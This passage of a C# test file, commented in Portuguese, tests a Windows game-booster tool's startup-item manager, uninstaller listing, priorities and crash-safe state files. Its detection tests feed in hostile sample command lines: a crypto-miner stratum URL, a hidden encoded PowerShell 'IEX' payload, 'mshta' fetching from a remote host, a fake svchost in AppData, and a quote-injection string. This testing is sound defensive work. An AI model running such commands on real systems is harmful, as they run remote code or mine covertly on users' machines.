// Teste sem efeito no sistema: só lê as listas, grava numa chave própria e fecha um processo criado aqui.
// Partes que podem rodar ao mesmo tempo: sem argumento (geral); --estado (quedas, recusas e arquivos estragados); --janela (janela pequena, botão e avisos);
// --longo (uso prolongado; melhor sozinho, porque mede o processador);
// uma pasta (telas, com imagens); uma pasta e 125 ou 150 (as mesmas telas com esse zoom do Windows).
// & "$env:windir\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /codepage:65001 /r:System.IO.Compression.dll /main:Teste /out:Teste.exe Teste.cs Otimizador.cs Extras.cs Turbo.cs Jogo.cs Prioridade.cs Geral.cs Monitor.cs Temperatura.cs Vigia.cs Tela.cs Resultado.cs ; .\Teste.exe
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

static class Teste
{
    const string Chave = @"Software\OtimizadorTeste";

    static void Verificar(bool ok, string nome)
    {
        Console.WriteLine((ok ? "ok     " : "FALHOU ") + nome);
        if (!ok) Environment.ExitCode = 1;
    }

    static object Lido(string valor)
    {
        using (var k = Registry.CurrentUser.OpenSubKey(Chave)) return k.GetValue(valor);
    }

    [System.Runtime.InteropServices.DllImport("gdi32.dll")]
    static extern int D3DKMTGetProcessSchedulingPriorityClass(IntPtr processo, out int classe);
    [System.Runtime.InteropServices.DllImport("kernel32.dll")]
    static extern bool GetProcessInformation(IntPtr processo, int tipo, ref int valor, int tamanho);
    [DllImport("kernel32.dll")] static extern bool GetProcessInformation(IntPtr processo, int tipo, [In, Out] int[] valores, int tamanho);

    static int Ps(string comando, string entrada)
    {
        var info = new ProcessStartInfo("powershell.exe", "-NoProfile -Command \"" + comando + "\"") { UseShellExecute = false, CreateNoWindow = true, RedirectStandardInput = true };
        using (var p = Process.Start(info))
        {
            var bytes = Console.InputEncoding.GetBytes(entrada); // direto, porque com o console em UTF-8 o Write põe uma marca no começo e estraga a primeira linha
            p.StandardInput.BaseStream.Write(bytes, 0, bytes.Length);
            p.StandardInput.BaseStream.Close();
            p.WaitForExit();
            return p.ExitCode;
        }
    }

    [DllImport("user32.dll", CharSet = CharSet.Unicode)] static extern IntPtr FindWindowExW(IntPtr dentro, IntPtr depois, string classe, string titulo);
    [DllImport("user32.dll")] static extern int GetWindowThreadProcessId(IntPtr janela, out int id);
    [DllImport("user32.dll", CharSet = CharSet.Unicode)] static extern int GetWindowTextW(IntPtr janela, System.Text.StringBuilder texto, int tamanho);
    [DllImport("user32.dll")] static extern IntPtr GetForegroundWindow();
    [DllImport("user32.dll")] static extern int GetWindowLongW(IntPtr janela, int campo);
    [DllImport("user32.dll")] static extern IntPtr GetDlgItem(IntPtr janela, int id);
    [DllImport("user32.dll")] static extern bool GetWindowRect(IntPtr janela, out Rectangle area);
    [DllImport("user32.dll")] static extern bool PrintWindow(IntPtr janela, IntPtr hdc, int opcoes);
    [DllImport("user32.dll")] static extern bool PostMessageW(IntPtr janela, int mensagem, IntPtr w, IntPtr l);

    // Quanto da área do controle o Windows mandou repintar de uma vez (0 a 1).
    class Pintura : NativeWindow
    {
        [DllImport("user32.dll")] static extern bool GetUpdateRect(IntPtr janela, out Rectangle area, bool apagar);
        public double Maior;
        readonly Size tamanho;
        public Pintura(Control c) { tamanho = c.ClientSize; AssignHandle(c.Handle); }
        protected override void WndProc(ref Message m)
        {
            Rectangle r; // Width e Height trazem a direita e o fundo
            if (m.Msg == 0x0F && GetUpdateRect(m.HWnd, out r, false)) Maior = Math.Max(Maior, (double)(r.Width - r.X) * (r.Height - r.Y) / (tamanho.Width * tamanho.Height));
            base.WndProc(ref m);
        }
    }

    static Control Achar(Control c, string nome) { return c.AccessibleName == nome ? c : c.Controls.Cast<Control>().Select(x => Achar(x, nome)).FirstOrDefault(x => x != null); }

    // Programas e desinstaladores falsos, em chave e pasta criadas aqui.
    static void TestarProgramas()
    {
        const string chave = Chave + @"\Programas";
        string pasta = Path.Combine(Path.GetTempPath(), "otimizador programa " + Process.GetCurrentProcess().Id);
        Directory.CreateDirectory(pasta);
        try
        {
            // O primeiro sai na hora e deixa outro processo removendo, como muitos desinstaladores fazem.
            File.WriteAllText(pasta + "\\sai.cmd", "@start \"\" /b cmd /c \"ping -n 5 127.0.0.1 >nul & reg delete HKCU\\" + chave + "\\Sai /f >nul\"\r\n@exit");
            File.WriteAllText(pasta + "\\fica.cmd", "@exit");
            Action<string, string, string, object> criar = (sub, nome, extra, valor) =>
            {
                using (var k = Registry.CurrentUser.CreateSubKey(chave + "\\" + sub))
                {
                    k.SetValue("DisplayName", nome);
                    k.SetValue("UninstallString", "\"" + pasta + "\\" + sub + ".cmd\"");
                    if (extra != null) k.SetValue(extra, valor);
                }
            };
            criar("Sai", "Programa A", "EstimatedSize", 5120);
            criar("Fica", "Realtek Audio Driver", null, null);
            criar("Oculto", "Peça interna", "SystemComponent", 1);
            criar("Edge", "Microsoft Edge", null, null);
            Func<List<Item>> ler = () => Sistema.Programas(RegistryHive.CurrentUser, RegistryView.Default, chave).OrderBy(i => i.Nome).ToList();
            var itens = ler();
            Verificar(itens.Count == 2 && itens[0].Detalhe == "Programa, 5 MB" && itens[0].Status == "" && itens[1].Status == "Com cuidado", "programas comuns, sem os ocultos e o Edge");
            Verificar(Sistema.Desinstalar(itens[0]) == null && ler().Count == 1, "desinstalar programa espera o processo auxiliar");
            string aviso = Sistema.Desinstalar(itens[1]);
            Verificar(aviso != null && aviso.Contains("continua instalado"), "desinstalação cancelada avisa");
        }
        finally { Registry.CurrentUser.DeleteSubKeyTree(chave, false); Directory.Delete(pasta, true); }
    }

    // Jogo falso, invisível e em tela cheia: o turbo e o modo jogo não podem fechá-lo.
    static void TestarJogoAberto()
    {
        string nome = "otimizador-jogo-" + Process.GetCurrentProcess().Id, exe = Path.Combine(Path.GetTempPath(), nome + ".exe"), lnk = Path.Combine(Sistema.Pasta, "a.lnk");
        File.Copy(Application.ExecutablePath, exe, true);
        var p = Process.Start(new ProcessStartInfo(exe, "--jogo-falso") { UseShellExecute = false });
        try
        {
            for (int i = 0; i < 100 && p.MainWindowHandle == IntPtr.Zero; i++) { Thread.Sleep(100); p.Refresh(); }
            Action<string> atalho = parametros =>
            {
                dynamic a = ((dynamic)Activator.CreateInstance(Type.GetTypeFromProgID("WScript.Shell"))).CreateShortcut(lnk);
                a.TargetPath = exe; a.Arguments = parametros; a.Save();
            };
            Directory.CreateDirectory(Sistema.Pasta);
            Verificar(Sistema.ProgramasAbertos().Any(i => i.Nome == nome && i.Exe.Equals(exe, StringComparison.OrdinalIgnoreCase)), "jogo aberto aparece para escolher");
            atalho("");
            bool semParametros = Sistema.JogoJaAberto(lnk) == nome;
            atalho("-applaunch 1");
            Verificar(Sistema.JogoJaAberto(exe) == nome && semParametros && Sistema.JogoJaAberto(lnk) == null && Sistema.JogoJaAberto(@"C:\outra\" + nome + ".exe") == null, "reconhecer o jogo que já está aberto");
            bool antes = Sistema.JogosEmUso().Contains(nome);
            Sistema.NotarTelaCheia(p.MainWindowHandle);
            var emUso = Sistema.JogosEmUso();
            string url = Path.Combine(Sistema.Pasta, "a.url");
            bool abrirUrl, abrirLnk, abrirExe;
            string peloUrl = Sistema.JogoPeloAtalho(url, out abrirUrl), peloLnk = Sistema.JogoPeloAtalho(lnk, out abrirLnk), peloExe = Sistema.JogoPeloAtalho(@"C:\outro.exe", out abrirExe);
            Verificar(peloUrl == nome && abrirUrl && peloLnk == nome && !abrirLnk && peloExe == null && abrirExe, "atalho de loja ou com parâmetros não fecha o jogo em tela cheia");
            Verificar(!antes && emUso.Contains(nome) && Sistema.AbertosTurbo().Any(i => i.Nome == nome) && !Sistema.AbertosTurbo(emUso).Any(i => i.Nome == nome), "turbo não fecha o jogo em tela cheia");
        }
        finally { p.Kill(); p.WaitForExit(); for (int i = 0; i < 20 && File.Exists(exe); i++) try { File.Delete(exe); } catch (UnauthorizedAccessException) { Thread.Sleep(100); } }
        Verificar(!Sistema.JogosEmUso().Contains(nome) && Sistema.JogoJaAberto(exe) == null, "jogo fechado deixa de contar");
    }

    static void TestarPartidas()
    {
        string m;
        Func<string, string, bool, bool, string, string> julgar = (arquivo, comando, ferramenta, existe, assinatura) => Sistema.Julgar(arquivo, comando, ferramenta, existe, assinatura, out m);
        const string ps = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", aviso = "⚠ Suspeito";
        Verificar(julgar(@"C:\x\a.exe", @"C:\x\a.exe -o stratum+tcp://p:3333", false, true, "Valid") == aviso
            && julgar(ps, ps + " -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA", true, true, "Valid") == aviso
            && julgar(@"C:\Windows\System32\mshta.exe", "mshta.exe http://a.b/c", true, true, "Valid") == aviso
            && julgar(@"C:\Users\a\AppData\Roaming\svchost.exe", "", false, true, "Valid") == aviso
            && julgar(@"C:\Users\a\AppData\Roaming\x\y.exe", "", false, true, "NotSigned") == aviso
            && julgar(@"C:\Program Files\x\y.exe", "", false, true, "HashMismatch") == aviso, "reconhecer minerador, comando escondido, nome falso e arquivo alterado");
        Verificar(julgar(@"C:\Program Files (x86)\Dropbox\Client\Dropbox.exe", "Dropbox.exe /systemstartup", false, true, "Valid") == "Normal"
            && julgar(@"C:\Windows\System32\subst.exe", @"subst.exe G: ""C:\Users\a\Dropbox\A&B""", true, true, "Valid") == "Normal"
            && julgar(@"C:\Users\a\Desktop\p\p.exe", "", false, true, "NotSigned") == "Conferir" && julgar(@"C:\x\sumiu.exe", "", false, false, "") == "Conferir"
            && julgar(ps, ps + @" -ExecutionPolicy Bypass -File C:\x\a.ps1", true, true, "Valid") == "Conferir", "programa comum não vira suspeito");
        Verificar(Sistema.SepararLinha(@"C:\Program Files\a b\c.exe -x y")[0] == @"C:\Program Files\a b\c.exe" && Sistema.SepararLinha(@"""C:\a b\c.exe"" /s")[1] == "/s"
            && Sistema.ArquivosCitados(@"/c ""C:\a b\x.bat"" & D:\y.ps1").SequenceEqual(new[] { @"C:\a b\x.bat", @"D:\y.ps1" })
            && Sistema.ArquivosCitados("-m:aeinv.dll -f:Atualizar").Single() == "aeinv.dll", "separar programa e arquivos do comando");
        Verificar(Sistema.Aspas("a'; calc ’b") == "'a''; calc ’’b'", "nome com aspas não vira comando");

        // De verdade, com itens criados aqui: desligar, ligar e remover, conferindo a cópia.
        const string run = @"Software\Microsoft\Windows\CurrentVersion\Run", aprovados = @"Software\Microsoft\Windows\CurrentVersion\Explorer\StartupApproved\Run";
        string nome = "OtimizadorTeste" + Process.GetCurrentProcess().Id, valor = @"C:\Windows\System32\cmd.exe /c exit";
        Func<List<Item>> meus = () => Sistema.Partidas().Where(i => i.Nome == nome).ToList();
        dynamic agenda = Activator.CreateInstance(Type.GetTypeFromProgID("Schedule.Service"));
        agenda.Connect();
        bool tarefa = false;
        try
        {
            using (var k = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(run)) k.SetValue(nome, valor);
            var i = meus().Single();
            Verificar(i.Status == "Ativo" && i.Detalhe.Contains("janela preta") && Sistema.InverterPartidas(new List<Item> { i }) == "" && (i = meus().Single()).Status == "Desativado"
                && Sistema.InverterPartidas(new List<Item> { i }) == "" && (i = meus().Single()).Status == "Ativo", "desligar e ligar o que abre sozinho");
            string r = Sistema.RemoverPartidas(new List<Item> { i });
            var copia = Directory.GetFiles(Path.Combine(Sistema.Pasta, "removidos"), "*.reg").Single();
            Verificar(r.StartsWith("Removidos: 1") && meus().Count == 0, "remover o que abre sozinho");
            Process.Start(new ProcessStartInfo("reg.exe", "import \"" + copia + "\"") { UseShellExecute = false, CreateNoWindow = true }).WaitForExit();
            using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(run)) Verificar((string)k.GetValue(nome) == valor, "a cópia traz o item de volta");

            // Os mesmos comandos do administrador, em uma tarefa do próprio usuário.
            try
            {
                dynamic d = agenda.NewTask(0);
                dynamic a = d.Actions.Create(0);
                a.Path = @"C:\Windows\System32\cmd.exe";
                a.Arguments = "/c exit";
                agenda.GetFolder("\\").RegisterTaskDefinition(nome + "'t", d, 2, null, null, 3, null);
                tarefa = true;
            }
            catch (Exception x) { Console.WriteLine("       tarefa de teste não criada: " + x.Message); }
            if (tarefa)
            {
                Func<Item> ler = () => Sistema.Partidas().SingleOrDefault(x => x.Nome == nome + "'t");
                Action<string> rodar = c => Process.Start(new ProcessStartInfo("powershell.exe", "-NoProfile -NonInteractive -EncodedCommand " + Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(Sistema.MontarAdmin(new[] { c })))) { UseShellExecute = false, CreateNoWindow = true }).WaitForExit();
                var t = ler();
                rodar(t.Desligar);
                bool desligou = ler().Status == "Desativado";
                rodar(t.Ligar);
                bool ligou = ler().Status == "Ativo";
                t.Copiar();
                rodar(t.Remover);
                tarefa = ler() != null;
                Verificar(desligou && ligou && !tarefa && Directory.GetFiles(Path.Combine(Sistema.Pasta, "removidos"), "*.xml").Length == 1, "desligar, ligar e remover tarefa agendada");
            }
        }
        finally
        {
            using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(run, true)) k.DeleteValue(nome, false);
            using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(aprovados, true)) if (k != null) k.DeleteValue(nome, false);
            if (tarefa) agenda.GetFolder("\\").DeleteTask(nome + "'t", 0);
        }
        var relogio = Stopwatch.StartNew();
        Sistema.Partidas();
        var todos = Sistema.PartidasComUso();
        Console.WriteLine("       reler o que abre sozinho: " + relogio.ElapsedMilliseconds + " ms");
        foreach (var i in todos) Console.WriteLine("       " + i.Aviso + " | " + i.Nome + " | " + i.Status + " | " + i.Uso + " | " + i.Detalhe + " | " + i.Extra + (i.Trava == null ? "" : " | trava"));
        Console.WriteLine("       " + Sistema.ResumoPartidas(todos).Replace("\r\n", " "));
        Verificar(todos.Count > 0 && todos.All(i => i.Exame != null && i.Aviso != null), "lista do que abre sozinho");
        Verificar(Sistema.Peso(20 << 20, 0) == "Leve: 20 MB, 0,0%" && Sistema.Peso(150 << 20, 0.2).StartsWith("Médio") && Sistema.Peso(20 << 20, 7).StartsWith("Pesado"), "peso de cada item");
        // O uso mostrado precisa bater com o que o Windows informa.
        var comparar = todos.FirstOrDefault(i => i.Uso.Contains(" MB"));
        if (comparar != null)
        {
            long mb = Process.GetProcessesByName(Path.GetFileNameWithoutExtension(comparar.Exe)).Sum(p => Privada(p.Id)) >> 20, lido = long.Parse(System.Text.RegularExpressions.Regex.Match(comparar.Uso, @"(\d+) MB").Groups[1].Value);
            Verificar(Math.Abs(mb - lido) <= Math.Max(20, mb / 5), "uso bate com o do Windows (" + comparar.Nome + ": " + lido + " e " + mb + " MB)");
        }
        var travado = new Item { Nome = "x", Chave = "x", Trava = "é driver" };
        Verificar(Sistema.RemoverPartidas(new List<Item> { travado }) == "x: é driver", "driver e parte do Windows nunca são removidos");
    }

    // Medição de verdade, mas sem ligar o turbo: a troca é só uma função vazia.
    static void TestarResultado()
    {
        Verificar(Sistema.ResumoResultado() == "" && Sistema.TextoFps().Contains("medido sozinho"), "sem resultado antes do primeiro turbo");
        string texto = Sistema.ComResultado(true, () => "feito");
        Console.WriteLine("       " + texto.Replace("\n", "\n       "));
        Verificar(texto.StartsWith("feito") && texto.Contains("quadros por segundo") && texto.Contains("pior 1%") && texto.Contains("RAM livre"), "medir antes e depois");
        Sistema.SalvarLinhas("resultado.txt", new[] { "30/12/2026 10:00", "61|31|72.4|900|210", "301|227|4|3200|120", "170" });
        texto = Sistema.ResumoResultado();
        Verificar(texto.Contains("61 → 301 (+393%)") && texto.Contains("72% → 4%") && texto.Contains("0,9 GB → 3,1 GB") && texto.Contains("área de trabalho: 170 MB") && texto.Contains("210 → 120"), "resumo do ganho");
        string quando;
        Verificar(string.Join(" ", Sistema.Medidas(out quando).Select(m => m.Ganho)) == "1 1 1 1 1 1" && quando == "30/12/2026 10:00", "tabela mostra o que melhorou");
        // Com o turbo já ligado, o "antes" guardado é mantido.
        Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
        Verificar(Sistema.ComResultado(false, () => "").Contains("72% →"), "modo jogo depois do turbo mantém a medida de antes");
        File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
        Sistema.SalvarLinhas("resultado.txt", new[] { "x", "1|2", "" });
        Verificar(Sistema.ResumoResultado() == "", "arquivo de resultado estragado não derruba a tela");
        Sistema.SalvarLinhas("resultado.txt", new[] { "30/12/2026 10:00", "200|100|5|900|210", "204|108|4|900|210" });
        Verificar(System.Text.RegularExpressions.Regex.Matches(Sistema.ResumoResultado(), "dentro da margem").Count == 2 && string.Join(" ", Sistema.Medidas(out quando).Select(m => m.Ganho)) == "0 0 0 0 0", "diferença pequena não é vendida como ganho");
        File.Delete(Path.Combine(Sistema.Pasta, "resultado.txt"));

        var h = new Sistema.Histograma();
        h.Somar(Enumerable.Range(0, 1000).Select(i => i % 100 == 99 ? 50f : 10f).Concat(new[] { 30000f }));
        Verificar(Math.Abs(h.Fps - 96.2) < 0.2 && Math.Abs(h.Pior - 20) < 0.2 && h.Quadros == 1000, "FPS da partida, sem contar o tempo fora do jogo");
        // Partida inteira pela memória compartilhada, lida em pedaços como faz o relógio da janela: nenhum quadro repetido nem perdido.
        int eu = Process.GetCurrentProcess().Id;
        Sistema.AnotarPartida(eu, "com");
        int mandados = 0;
        for (int volta = 0; volta < 4; volta++)
        {
            for (int i = 0; i < 20; i++) { Sistema.AnotarQuadro(eu, Stopwatch.GetTimestamp(), false); mandados++; Thread.Sleep(5); }
            Sistema.AnotarPartida(eu, "com");
        }
        Verificar(Sistema.QuadrosDaPartida == mandados - 1, // o primeiro só marca o começo
            "partida conta cada quadro uma vez (" + Sistema.QuadrosDaPartida + " de " + mandados + ")");
        Verificar(Sistema.FecharPartida() == "" && Sistema.LerLinhas("fps.txt").Length == 0, "partida curta não entra no histórico");
        Sistema.SalvarLinhas("fps.txt", new[] { "jogo|sem|50|20|600", "jogo|com|60|30|600", "jogo|com|90|60|1200", "outro|com|100|80|100" });
        Verificar(Sistema.ResumoFps() == "outro: com turbo 100 FPS (pior 1%: 80)\njogo: sem turbo 50 FPS (pior 1%: 20) → com turbo 80 FPS (pior 1%: 50), +60%", "comparar as partidas com e sem turbo");
        File.Delete(Path.Combine(Sistema.Pasta, "fps.txt"));
    }

    [DllImport("user32.dll", CharSet = CharSet.Unicode)]
    static extern int GetClassNameW(IntPtr janela, System.Text.StringBuilder nome, int tamanho);
    [DllImport("user32.dll")]
    static extern IntPtr SendMessageW(IntPtr janela, int mensagem, IntPtr w, IntPtr l);

    // Memória só do processo, pelo contador do Windows que o Gerenciador de Tarefas mostra.
    static long Privada(int id)
    {
        using (var b = new System.Management.ManagementObjectSearcher("SELECT WorkingSetPrivate FROM Win32_PerfRawData_PerfProc_Process WHERE IDProcess=" + id))
            return b.Get().Cast<System.Management.ManagementObject>().Sum(o => Convert.ToInt64(o["WorkingSetPrivate"]));
    }

    [DllImport("kernel32.dll")] static extern bool SetProcessInformation(IntPtr processo, int tipo, int[] valores, int tamanho);

    // O que pode deixar o PC em estado ruim: quedas no meio, recusa do administrador e arquivos estragados.
    static void TestarEstado()
    {
        string eu = Application.ExecutablePath, id = Process.GetCurrentProcess().Id.ToString(), tmp = Path.GetTempPath();
        Directory.CreateDirectory(Sistema.Pasta);
        Func<string, string> em = a => Path.Combine(Sistema.Pasta, a);

        // Derrubado no meio de uma gravação, 25 vezes: o arquivo de controle sempre fica inteiro.
        int inteiros = 0, lidos = 0;
        var sorte = new Random(1);
        for (int i = 0; i < 25; i++)
        {
            using (var p = Process.Start(new ProcessStartInfo(eu, "--gravar \"" + Sistema.Pasta + "\"") { UseShellExecute = false, CreateNoWindow = true })) { Thread.Sleep(150 + sorte.Next(60)); p.Kill(); p.WaitForExit(); }
            if (!File.Exists(em("turbo.txt"))) continue;
            var l = File.ReadAllLines(em("turbo.txt"));
            lidos++;
            if (l.Length == 501 && l[500] == "fim" && l.Take(500).Distinct().Count() == 1) inteiros++;
        }
        Verificar(lidos > 20 && inteiros == lidos, "derrubado no meio da gravação, o arquivo fica inteiro (" + inteiros + " de " + lidos + ")");
        // Enquanto um grava, o outro nunca vê o arquivo sumir: a guarda acharia que o turbo acabou.
        int sumiu = 0, pela_metade = 0;
        bool fim = false;
        var olhar = System.Threading.Tasks.Task.Run(() => { while (!fim) { if (!File.Exists(em("turbo.txt"))) sumiu++; int n = Sistema.LerLinhas("turbo.txt").Length; if (n != 2 && n != 501) pela_metade++; } });
        for (int i = 0; i < 300; i++) Sistema.SalvarLinhas("turbo.txt", new[] { "a", "b" });
        fim = true;
        olhar.Wait();
        Verificar(sumiu == 0 && pela_metade == 0, "o arquivo nunca some nem aparece pela metade durante a troca");
        File.Delete(em("turbo.txt"));

        // Recusa do administrador ao ligar: nada mudou, e o que estava anotado de antes fica igual.
        Func<string> plano = () => { using (var p = Process.Start(new ProcessStartInfo("powercfg.exe", "/getactivescheme") { UseShellExecute = false, CreateNoWindow = true, RedirectStandardOutput = true })) return System.Text.RegularExpressions.Regex.Match(p.StandardOutput.ReadToEnd(), "[0-9a-fA-F-]{36}").Value; };
        string planoAntes = plano();
        bool animava = Sistema.Recursos().Single(i => i.Nome == "Animações das janelas").Ativo;
        int pedidos = 0;
        Sistema.AbrirAdmin = i => { pedidos++; throw new System.ComponentModel.Win32Exception(1223); };
        Func<Action, bool> recusou = a => { try { a(); return false; } catch (System.ComponentModel.Win32Exception) { return true; } };
        Func<bool> igual = () => plano() == planoAntes && Sistema.Recursos().Single(i => i.Nome == "Animações das janelas").Ativo == animava;
        Verificar(recusou(() => Sistema.LigarTurbo(new List<Item>())) && pedidos == 1 && !Sistema.TurboLigado && !File.Exists(em("turbo.txt")) && igual(), "recusar o administrador ao ligar não muda nada");
        var antigo = new[] { planoAntes, "Desativado", "Fax" };
        Sistema.SalvarLinhas("turbo.txt", antigo);
        var data = DateTime.Now.AddYears(-1);
        File.SetLastWriteTime(em("turbo.txt"), data);
        Verificar(recusou(() => Sistema.LigarTurbo(new List<Item>(), true)) && Sistema.LerLinhas("turbo.txt").SequenceEqual(antigo) && Math.Abs((File.GetLastWriteTime(em("turbo.txt")) - data).TotalSeconds) < 2 && igual(), "recusar mantém a anotação de antes, sem serviços a mais");
        // O modo jogo inteiro, recusado: nem jogo, nem área de trabalho, nem resolução.
        File.Delete(em("turbo.txt"));
        Verificar(recusou(() => Sistema.Jogar(@"C:\nao existe\j.exe", new List<Item>(), "nenhum")) && !Sistema.ModoJogo && !Sistema.TurboLigado && Sistema.AreaDeTrabalhoAberta && !File.Exists(em("resolucao.txt")) && !File.Exists(em("prioridades.txt")) && igual(), "recusar no modo jogo não deixa nada pela metade");
        // Recusa ao encerrar, com um serviço que ficou parado: o turbo continua ligado e dá para tentar de novo.
        string parado = System.ServiceProcess.ServiceController.GetServices().First(s => s.Status == System.ServiceProcess.ServiceControllerStatus.Stopped && s.StartType == System.ServiceProcess.ServiceStartMode.Manual).ServiceName;
        antigo = new[] { planoAntes, "Desativado", parado };
        Sistema.SalvarLinhas("turbo.txt", antigo);
        pedidos = 0;
        Verificar(recusou(() => Sistema.DesligarTurbo()) && pedidos == 1 && Sistema.TurboLigado && Sistema.LerLinhas("turbo.txt").SequenceEqual(antigo), "recusar ao encerrar mantém o turbo ligado, inteiro");

        // O PC desliga com o turbo ligado: energia e animações já voltam; os serviços ficam anotados para depois.
        Sistema.DevolverAoDesligar();
        Verificar(string.Join("|", Sistema.LerLinhas("turbo.txt")) == "|Desativado|" + parado && plano() == planoAntes, "ao desligar o PC, energia e animações voltam e os serviços ficam anotados");
        Sistema.DevolverAoDesligar();
        Verificar(string.Join("|", Sistema.LerLinhas("turbo.txt")) == "|Desativado|" + parado, "devolver duas vezes não muda nada");

        // Todos os arquivos vazios, com zeros (queda de energia), com lixo e de versões antigas: nada pode dar erro.
        var arquivos = new[] { "turbo.txt", "modojogo.txt", "jogos.txt", "prioridades.txt", "resolucao.txt", "placa.txt", "resultado.txt", "fps.txt", "fechados.txt", "excecoes.txt", "fechar.txt", "botao.txt", "monitor.txt", "pontos.txt", "servicos-desligados.txt" };
        var conteudos = new Dictionary<string, byte[]> { { "vazio", new byte[0] }, { "zeros", new byte[300] }, { "lixo", Enumerable.Range(0, 600).Select(i => (byte)(i * 37 % 256)).ToArray() },
            { "antigo", System.Text.Encoding.UTF8.GetBytes("C:\\a<b>\"|?*|1280 x 720, 60 Hz|cheia\r\n|||||\r\n-1|x|9999999999999|NaN|jogo|x\r\n123|456|Normal|2|outro|velho\r\n") } };
        foreach (var c in conteudos)
        {
            foreach (var a in arquivos) File.WriteAllBytes(em(a), c.Value);
            string erro = "";
            Action<string, Action> passo = (nome, a) => { try { a(); } catch (Exception x) { erro += " " + nome + ": " + x.GetType().Name + " " + x.Message; } };
            string quando;
            passo("jogos", () => { Sistema.Jogos().ForEach(x => Path.GetFileName(x)); Sistema.JogosEmUso(); Sistema.TelaDoJogo("x"); });
            passo("jogo aberto", () => { Path.GetFileName(Sistema.JogoAberto); Sistema.JogoApareceu(); var t = Sistema.TelaPendente; Sistema.EncherTela(); });
            passo("resultado", () => { Sistema.Medidas(out quando); Sistema.ResumoResultado(); Sistema.TextoFps(); });
            passo("listas", () => { Sistema.Excecoes(); Sistema.Reabertos(); Sistema.Pontos(); Sistema.ServicosTurbo(true); });
            passo("botão", () => { using (var b = new BotaoDesligar()) b.Salvar(); });
            passo("prioridades", () => { Sistema.ResumoPrioridade(); Sistema.RestaurarPrioridades(); });
            passo("turbo", () => { var t = Sistema.TurboLigado; Sistema.ParadosPeloTurbo(); Sistema.DevolverAoDesligar(); });
            passo("encerrar", () => { string f = Sistema.EncerrarModoJogo(); if (f != "") throw new Exception(f); });
            passo("desligar", () => Sistema.DesligarTurbo());
            passo("lembrar", () => { Sistema.LembrarJogo(@"C:\j.exe"); if (Sistema.Jogos()[0] != @"C:\j.exe") throw new Exception("não lembrou"); });
            Verificar(erro == "" && !Sistema.ModoJogo && !Sistema.TurboLigado && plano() == planoAntes, "arquivos com conteúdo " + c.Key + " não dão erro" + erro);
            foreach (var a in arquivos) File.Delete(em(a));
        }
        // Só de leitura ou preso: uma falha não impede os outros passos de voltar.
        Sistema.SalvarLinhas("modojogo.txt", new[] { "x" });
        Sistema.SalvarLinhas("prioridades.txt", new[] { "x" });
        using (File.Open(em("prioridades.txt"), FileMode.Open, FileAccess.Read, FileShare.Read))
        {
            string f = Sistema.EncerrarModoJogo();
            Verificar(f != "" && !Sistema.ModoJogo, "uma falha ao encerrar o modo jogo é avisada e não impede o resto");
        }
        File.Delete(em("prioridades.txt"));

        Sistema.AbrirAdmin = Process.Start; // até aqui, nada podia pedir administrador de verdade

        // Prioridades: quem já estava em economia volta para ela, e o que um programa rebaixado abriu também volta ao normal.
        string pai = "otimizador-pai2-" + id, aux = "otimizador-aux2-" + id;
        File.Copy(Path.Combine(Environment.SystemDirectory, "cmd.exe"), tmp + pai + ".exe"); File.Copy(Path.Combine(Environment.SystemDirectory, "PING.EXE"), tmp + aux + ".exe");
        var economico = Process.Start(new ProcessStartInfo(eu, "--dormir") { UseShellExecute = false, CreateNoWindow = true });
        try
        {
            SetProcessInformation(economico.Handle, 4, new[] { 1, 1, 1 }, 12);
            SetProcessInformation(economico.Handle, 0, new[] { 3 }, 4);
            Func<int[]> estado = () => { int[] m = { 0 }, e = { 1, 0, 0 }; GetProcessInformation(economico.Handle, 0, m, 4); GetProcessInformation(economico.Handle, 4, e, 12); economico.Refresh(); return new[] { m[0], e[1], e[2], (int)economico.PriorityClass }; };
            var antes = estado();
            var p = Process.Start(new ProcessStartInfo(tmp + pai + ".exe", "/c \"ping -n 3 127.0.0.1 >nul & \"" + tmp + aux + ".exe\" -n 60 127.0.0.1\"") { UseShellExecute = false, CreateNoWindow = true });
            Thread.Sleep(300);
            bool aceitou = Sistema.Priorizar(economico, "outro") && Sistema.Priorizar(p, "outro");
            var durante = estado();
            for (int i = 0; i < 60 && Process.GetProcessesByName(aux).Length == 0; i++) Thread.Sleep(100);
            var filho = Process.GetProcessesByName(aux).Single();
            bool nasceuBaixo = filho.PriorityClass == ProcessPriorityClass.BelowNormal;
            Sistema.RestaurarPrioridades();
            filho.Refresh(); p.Refresh();
            Verificar(aceitou && antes[0] == 3 && durante[0] == 2 && estado().SequenceEqual(antes), "programa que já economizava volta a economizar (" + string.Join("/", antes) + " e " + string.Join("/", estado()) + ")");
            Verificar(nasceuBaixo && filho.PriorityClass == ProcessPriorityClass.Normal && p.PriorityClass == ProcessPriorityClass.Normal, "o que foi aberto durante o jogo por um programa rebaixado também volta ao normal");
        }
        finally
        {
            economico.Kill();
            foreach (var p in Process.GetProcessesByName(pai).Concat(Process.GetProcessesByName(aux))) try { p.Kill(); p.WaitForExit(); } catch (InvalidOperationException) { }
            File.Delete(tmp + pai + ".exe"); File.Delete(tmp + aux + ".exe");
        }

        // Placa de vídeo do jogo: grava, desfaz, respeita a sua escolha e o que você mudou no meio.
        const string placas = @"Software\Microsoft\DirectX\UserGpuPreferences";
        string jogo = em("jogo da placa.exe");
        File.WriteAllText(jogo, "");
        Func<string> placa = () => { using (var k = Registry.CurrentUser.OpenSubKey(placas)) return k == null ? null : (string)k.GetValue(jogo); };
        Action<string> por = v => { using (var k = Registry.CurrentUser.CreateSubKey(placas)) k.SetValue(jogo, v); };
        bool haviaChave = Registry.CurrentUser.OpenSubKey(placas) != null;
        try
        {
            Sistema.PreferirPlaca(jogo);
            string gravada = placa();
            Sistema.DevolverPlaca();
            bool sumiuPlaca = placa() == null;
            por("SwapEffectUpgradeEnable=1;");
